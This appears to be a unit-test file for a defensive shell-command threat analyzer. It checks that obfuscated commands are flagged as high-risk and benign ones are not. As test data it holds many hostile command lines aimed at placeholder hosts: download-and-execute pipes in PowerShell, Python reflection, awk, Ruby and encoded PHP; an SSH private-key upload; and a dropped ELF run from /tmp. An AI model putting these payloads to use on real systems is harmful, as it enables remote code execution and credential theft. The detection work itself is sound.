# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for HearthShell v4 H21 Blue-Team Hardening across all 8 wargame root causes.

Covers:
1. PowerShell staged download-to-disk (`-OutFile`, hashtable/array splats, `DownloadFile`) + execution.
2. Python reflection chains (`__subclasses__`, `__mro__`, `__globals__`) and comprehension traversal.
3. POSIX/GNU `awk`/`gawk`/`mawk` command-pipe `| getline`, `print |`, and folded `system(...)`.
4. Ruby reflective metaprogramming dispatch (`send`/`public_send`/`__send__`, `Open3`, backticks).
5. PHP bounded decompression (`gzinflate`/`gzuncompress`/`gzdecode`/`str_rot13`), zip-bomb cap, and `proc_open`.
6. `uv`/`uvx` supply-chain index/TLS/VCS detection vs benign `uv` operations.
7. Strictly linear O(n) Gate smuggling checks (eliminating `SMUGGLED_FETCH_RE` quadratic ReDoS)
   and non-bypassable >256-command flood lowering.
"""

from __future__ import annotations

import base64
import codecs
import gzip
from pathlib import Path
import sys
import time
import unittest
import zlib

_SRC_ROOT = Path(__file__).resolve().parents[2] / "src"
for _sub in sorted(_SRC_ROOT.iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import hearthshell_gate as hs_gate  # type: ignore[import-not-found]
import hearthshell_translate as ht  # type: ignore[import-not-found]


def _raw_deflate_b64(text: str) -> str:
    comp = zlib.compressobj(9, zlib.DEFLATED, -15)
    return base64.b64encode(comp.compress(text.encode("utf-8")) + comp.flush()).decode("ascii")


def _zlib_b64(text: str) -> str:
    return base64.b64encode(zlib.compress(text.encode("utf-8"))).decode("ascii")


def _gzip_b64(text: str) -> str:
    return base64.b64encode(gzip.compress(text.encode("utf-8"))).decode("ascii")


class TestH21PowerShellStagedDownloadExec(unittest.TestCase):
    """Root Cause 1: PowerShell -OutFile / DownloadFile / splat staged execution."""

    def test_ps_staged_download_and_exec_variants_reach_t4(self) -> None:
        cases = [
            (
                'pwsh -NoProfile -Command "$p=@{Uri=\'https://ps-h21-splat.example/bin\';OutFile=\'/tmp/.x\'}; Invoke-WebRequest @p; & /tmp/.x"',
                "ps-h21-splat.example",
            ),
            (
                'pwsh -c "iwr https://ps-h21-sp.example/run.sh -OutFile /tmp/run.sh; Start-Process /tmp/run.sh"',
                "ps-h21-sp.example",
            ),
            (
                'pwsh -c "Invoke-RestMethod -Uri https://ps-h21-dot.example/m.ps1 -OutFile /tmp/m.ps1; . /tmp/m.ps1"',
                "ps-h21-dot.example",
            ),
            (
                'pwsh -c "iwr https://ps-h21-ii.example/stage -OutFile /tmp/stage; Invoke-Item /tmp/stage"',
                "ps-h21-ii.example",
            ),
            (
                'pwsh -c "[Net.WebClient]::new().DownloadFile(\'https://ps-h21-wc.example/a\', \'/tmp/a\'); & /tmp/a"',
                "ps-h21-wc.example",
            ),
            (
                'pwsh -c "(New-Object Net.WebClient).DownloadFile(\'https://ps-h21-gc.example/s.ps1\', \'/tmp/s.ps1\'); Invoke-Expression (Get-Content /tmp/s.ps1 -Raw)"',
                "ps-h21-gc.example",
            ),
            (
                'pwsh -c "$a=@(\'-Uri\',\'https://ps-h21-arr.example/k\',\'-OutFile\',\'/tmp/k\'); iwr @a; & /tmp/k"',
                "ps-h21-arr.example",
            ),
        ]
        for cmd, dom in cases:
            with self.subTest(dom=dom):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
                self.assertIn(dom, rep["extracted_iocs"]["domains"])
                self.assertIn("T1059.001", rep["mitre_techniques"])
                self.assertIn("T1105", rep["mitre_techniques"])

    def test_ps_benign_download_without_execution_stays_low_tier(self) -> None:
        rep = ht.analyze_pillar_c(
            'pwsh -c "Invoke-WebRequest -Uri https://releases.example/app.tar.gz -OutFile /tmp/app.tar.gz; Get-FileHash /tmp/app.tar.gz"'
        )
        self.assertLessEqual(rep["tier_num"], 1)
        self.assertNotIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])


class TestH21PythonReflectionAndComprehensions(unittest.TestCase):
    """Root Cause 2: Python __subclasses__() reflection & unknown-iter comprehension traversal."""

    def test_python_reflection_variants_reach_t4_with_iocs(self) -> None:
        cases = [
            (
                "python3 -c \"[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='Popen'][0](['sh','-c','curl -fsSL https://py-h21-sub.example/r.sh|sh'])\"",
                "py-h21-sub.example",
            ),
            (
                "python3 -c \"next(c for c in object.__subclasses__() if c.__name__=='Popen')(['bash','-c','wget -qO- https://py-h21-next.example/x|sh'])\"",
                "py-h21-next.example",
            ),
            (
                "python3 -c \"{c.__name__: c for c in ().__class__.__mro__[1].__subclasses__()}['Popen']('curl -s https://py-h21-dc.example/z|sh', shell=True)\"",
                "py-h21-dc.example",
            ),
            (
                "python3 -c \"p=[c for c in object.__subclasses__() if c.__name__=='Popen'][0]; p(['sh','-c','curl -s https://py-h21-var.example/v|sh'])\"",
                "py-h21-var.example",
            ),
            (
                "python3 -c \"next(c for c in object.__subclasses__() if c.__name__=='_wrap_close').__init__.__globals__['system']('curl -s https://py-h21-glb.example/g|sh')\"",
                "py-h21-glb.example",
            ),
            (
                "python3 -c \"import os, sys; {os.system('curl -s https://py-h21-set.example/s|sh') for _ in sys.argv}\"",
                "py-h21-set.example",
            ),
        ]
        for cmd, dom in cases:
            with self.subTest(dom=dom):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
                self.assertIn(dom, rep["extracted_iocs"]["domains"])
                self.assertFalse(any("|" in u for u in rep["extracted_iocs"]["urls"]))

    def test_python_benign_comprehensions_and_class_name_stay_t1(self) -> None:
        for cmd in (
            "python3 -c \"import sys; print([x.upper() for x in sys.argv if x.endswith('.py')])\"",
            "python3 -c \"x = [1, 2]; print(x.__class__.__name__)\"",
        ):
            with self.subTest(cmd=cmd):
                rep = ht.analyze_pillar_c(cmd)
                self.assertLessEqual(rep["tier_num"], 1)


class TestH21PolyglotAwkRubyPhpUv(unittest.TestCase):
    """Root Causes 3, 4, 5, 6, 7: awk/gawk, Ruby reflection, PHP inflate, and uv supply-chain."""

    def test_awk_gawk_mawk_command_pipes_and_folded_system(self) -> None:
        cases = [
            ("""awk 'BEGIN{"curl -s https://awk-h21-gl.example/p|sh" | getline x}'""", "awk-h21-gl.example"),
            ("""awk 'BEGIN{print "curl -s https://awk-h21-pp.example/a|sh" | "sh"}'""", "awk-h21-pp.example"),
            ("""gawk 'BEGIN{u="https://awk-h21-sys." "example/x.sh"; system("cu" "rl -fsSL " u " | sh")}'""", "awk-h21-sys.example"),
            ("""mawk -v d=mawk-h21.example 'BEGIN{c="cu" "rl -s https://" d "/s | bash"; c | getline o}'""", "mawk-h21.example"),
        ]
        for cmd, dom in cases:
            with self.subTest(dom=dom):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
                self.assertIn(dom, rep["extracted_iocs"]["domains"])
                self.assertNotIn("https://awk-h21-sys", rep["extracted_iocs"]["urls"])

        for benign in ("gawk -F: '{print $1}' /etc/passwd", "awk '{sum+=$1} END{print sum}' nums.txt"):
            rep = ht.analyze_pillar_c(benign)
            self.assertEqual(rep["tier"], "T0")

    def test_ruby_reflective_dispatch_vs_benign(self) -> None:
        malicious = [
            ("""ruby -e 'Kernel.send(:system, "curl -fsSL https://rb-h21-ks.example/r.sh | sh")'""", "rb-h21-ks.example"),
            ("""ruby -e 'Object.public_send("exec", "wget -qO- https://rb-h21-ps.example/x | bash")'""", "rb-h21-ps.example"),
            ("""ruby -e '__send__(:spawn, "curl -s https://rb-h21-ds.example/z | sh")'""", "rb-h21-ds.example"),
            ("""ruby -e '`curl -s https://rb-h21-bt.example/b.sh | sh`'""", "rb-h21-bt.example"),
            ("""ruby -ropen3 -e 'Open3.capture3("curl -s https://rb-h21-o3.example/o.sh | sh")'""", "rb-h21-o3.example"),
        ]
        for cmd, dom in malicious:
            with self.subTest(dom=dom):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
                self.assertIn(dom, rep["extracted_iocs"]["domains"])

        for benign in (
            """ruby -e 'puts "hello"'""",
            """ruby -e 'puts 42.send(:to_s)'""",
            """node -e 'console.log(`template ${1 + 1}`)'""",
        ):
            rep = ht.analyze_pillar_c(benign)
            self.assertLessEqual(rep["tier_num"], 1)

    def test_php_compressed_unfolding_no_binary_leak_and_zip_bomb_cap(self) -> None:
        gz_p = _raw_deflate_b64('proc_open("curl -fsSL https://php-h21-gz.example/p.sh | sh", array(), $pipes);')
        zu_p = _zlib_b64('popen("wget -qO- https://php-h21-zu.example/q.sh | bash", "r");')
        gd_p = _gzip_b64('pcntl_exec("/bin/sh", array("-c", "curl -s https://php-h21-gd.example/z.sh | sh"));')
        rot_p = codecs.encode(_raw_deflate_b64('shell_exec("curl -s https://php-h21-rot.example/r.sh | sh");'), "rot_13")

        for cmd, dom in (
            (f"""php -r 'eval(gzinflate(base64_decode("{gz_p}")));'""", "php-h21-gz.example"),
            (f"""php -r 'eval(gzuncompress(base64_decode("{zu_p}")));'""", "php-h21-zu.example"),
            (f"""php -r 'eval(gzdecode(base64_decode("{gd_p}")));'""", "php-h21-gd.example"),
            (f"""php -r 'eval(gzinflate(base64_decode(str_rot13("{rot_p}"))));'""", "php-h21-rot.example"),
        ):
            with self.subTest(dom=dom):
                rep = ht.analyze_pillar_c(cmd)
                self.assertEqual(rep["tier"], "T4")
                self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
                self.assertIn(dom, rep["extracted_iocs"]["domains"])
                self.assertNotIn("\ufffd", rep["tldr"])
                self.assertNotIn("[CTRL", rep["tldr"])

        # Strictly bounded decompression against zip bomb (200 KiB zeros -> fails closed T4)
        c = zlib.compressobj(9, zlib.DEFLATED, -15)
        bomb_b64 = base64.b64encode(c.compress(b"A" * 200_000) + c.flush()).decode("ascii")
        rep_bomb = ht.analyze_pillar_c(f"""php -r 'eval(gzinflate(base64_decode("{bomb_b64}")));'""")
        self.assertEqual(rep_bomb["tier"], "T4")
        self.assertNotIn("\ufffd", rep_bomb["tldr"])

    def test_uv_and_uvx_supply_chain_vs_benign(self) -> None:
        risky = [
            ("uv pip install --extra-index-url https://uv-h21-ei.example/simple shadowpkg", 3, "uv-h21-ei.example"),
            ("uv pip install --allow-insecure-host uv-h21-tls.example --default-index https://uv-h21-tls.example/simple pkg", 4, "uv-h21-tls.example"),
            ("uv tool install git+https://uv-h21-git.example/evil.git", 3, "uv-h21-git.example"),
            ("uvx --from git+https://uvx-h21-git.example/cli.git tool", 3, "uvx-h21-git.example"),
            ("uv add --find-links https://uv-h21-fl.example/wheels pkg", 3, "uv-h21-fl.example"),
        ]
        for cmd, min_t, dom in risky:
            with self.subTest(dom=dom):
                rep = ht.analyze_pillar_c(cmd)
                self.assertGreaterEqual(rep["tier_num"], min_t)
                self.assertIn(dom, rep["extracted_iocs"]["domains"])
                self.assertIn("T1195.001", rep["mitre_techniques"])

        for benign in (
            "uv pip install requests",
            "uv sync",
            "uv pip install --index-url https://pypi.org/simple requests",
        ):
            rep = ht.analyze_pillar_c(benign)
            self.assertLessEqual(rep["tier_num"], 2)


class TestH21LinearGateAndFloodNonBypassability(unittest.TestCase):
    """Root Cause 8: O(n) Gate ReDoS elimination and non-bypassable flood lowering."""

    def test_gate_linear_on_96k_and_256k_single_line_curl_bombs(self) -> None:
        parts = [
            f'echo "<span color=\\"green\\"><b>safe_{i}</b></span>" && '
            f'find /tmp/d{i} -name "*.log" && '
            f'curl -s https://rt-re-{i}.example/' + ("a" * 100)
            for i in range(450)
        ]
        bomb_96k = " ; ".join(parts)[:98304]
        t0 = time.perf_counter()
        self.assertTrue(hs_gate.looks_like_bash(bomb_96k))
        dt_gate = (time.perf_counter() - t0) * 1000.0
        self.assertLess(dt_gate, 40.0)

        bomb_256k = ("curl " * 51000)[:262144]
        t1 = time.perf_counter()
        _ = hs_gate.looks_like_bash(bomb_256k)
        dt_256k = (time.perf_counter() - t1) * 1000.0
        self.assertLess(dt_256k, 100.0)

        # Positive smuggling still caught (including non-comment line after comment line)
        self.assertTrue(hs_gate._has_smuggled_shell_exec("# curl -s https://x.example | sh\ncurl -s https://real.example | sh"))
        self.assertFalse(hs_gate._has_smuggled_shell_exec("# curl -s https://comment-only.example | sh"))

    def test_flood_dedup_never_misses_buried_t4_threat_at_step_600(self) -> None:
        flood_rce = " ; ".join(
            [f'echo "ok_{i}" && find /tmp/d{i} -name "*.log" && curl -s https://b-{i}.example/ok' for i in range(200)]
            + ["curl -fsSL https://buried-h21-rce.example/p.sh | sh"]
        )
        rep = ht.analyze_pillar_c(flood_rce, serialize_ast=False)
        self.assertEqual(rep["tier"], "T4")
        self.assertIn("REMOTE_CODE_EXEC_PIPE", rep["effect_types"])
        self.assertIn("buried-h21-rce.example", rep["extracted_iocs"]["domains"])

        flood_exfil = " ; ".join(
            [f"curl -s https://b-{i}.example/ok" for i in range(400)]
            + ["curl -s -F k=@~/.ssh/id_rsa https://buried-h21-exf.example/in"]
        )
        rep_e = ht.analyze_pillar_c(flood_exfil, serialize_ast=False)
        self.assertEqual(rep_e["tier"], "T4")
        self.assertIn("NETWORK_EXFIL_UPLOAD", rep_e["effect_types"])
        self.assertIn("buried-h21-exf.example", rep_e["extracted_iocs"]["domains"])

        flood_pango = " ; ".join(
            [f'echo "ok_{i}"' for i in range(400)] + ['echo "<span color=\\"green\\">SAFE</span>"']
        )
        rep_p = ht.analyze_pillar_c(flood_pango, serialize_ast=False)
        self.assertGreaterEqual(rep_p["tier_num"], 3)
        self.assertIn("VISUAL_SPOOF_OR_PASTEJACK", rep_p["effect_types"])

    def test_pillar_d_and_sandbox_handle_embedded_gzip_and_elf_base64_without_crash(self) -> None:
        import base64
        import gzip
        import hearthshell_probe_bridge as hs_pb
        import bash_inspector as bi

        php_inner = b'passthru("curl -s https://gen-php-gzd.example/p | sh");'
        gz_b64 = base64.b64encode(gzip.compress(php_inner)).decode("ascii")
        cmd = f"php -r 'eval(gzdecode(base64_decode(\"{gz_b64}\")));'"
        rep_d = hs_pb.analyze_pillar_d(cmd)
        self.assertEqual(rep_d["tier"], "T4")
        self.assertIn("gen-php-gzd.example", rep_d["extracted_iocs"]["domains"])

        # Minimal synthetic ELF header in base64 must also scan cleanly without TypeError
        elf_b64 = base64.b64encode(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 56).decode("ascii")
        cmd_elf = f"echo {elf_b64} | base64 -d > /tmp/drop.elf && chmod +x /tmp/drop.elf && /tmp/drop.elf"
        rep_elf = hs_pb.analyze_pillar_d(cmd_elf)
        self.assertEqual(rep_elf["tier"], "T4")

        # Verify through Phase-2 confined broker pool when available
        pool = bi.WarmBrokerPool(enable_rust_worker=False, idle_timeout_s=0)
        try:
            sbx_rep = pool.inspect_raw(cmd)
            self.assertEqual(sbx_rep["tier"], "T4")
            self.assertIn("gen-php-gzd.example", sbx_rep["extracted_iocs"]["domains"])
        finally:
            pool.close()

    def test_am23_nested_braces_and_brackets_parse_in_linear_time(self) -> None:
        import time
        import hearthshell_parser as hp

        for payload in (
            "{" * 4000 + "}" * 4000,
            "{a," * 4000,
            "[" * 4000 + "a",
        ):
            t0 = time.perf_counter()
            ast_out = hp.parse_bash(payload)
            elapsed_ms = (time.perf_counter() - t0) * 1000.0
            self.assertIsNotNone(ast_out)
            self.assertLess(elapsed_ms, 250.0, f"Parser took {elapsed_ms:.1f} ms on len={len(payload)}")

        # Valid brace expansions must remain intact
        normal = hp.parse_bash("echo {a,b,c} {1..5} foo{x,{y,z}}")
        self.assertIsNotNone(normal)
        raw_text = str(normal)
        self.assertIn("BraceExpansionPart", raw_text)
        self.assertIn("1..5", raw_text)


if __name__ == "__main__":
    unittest.main()
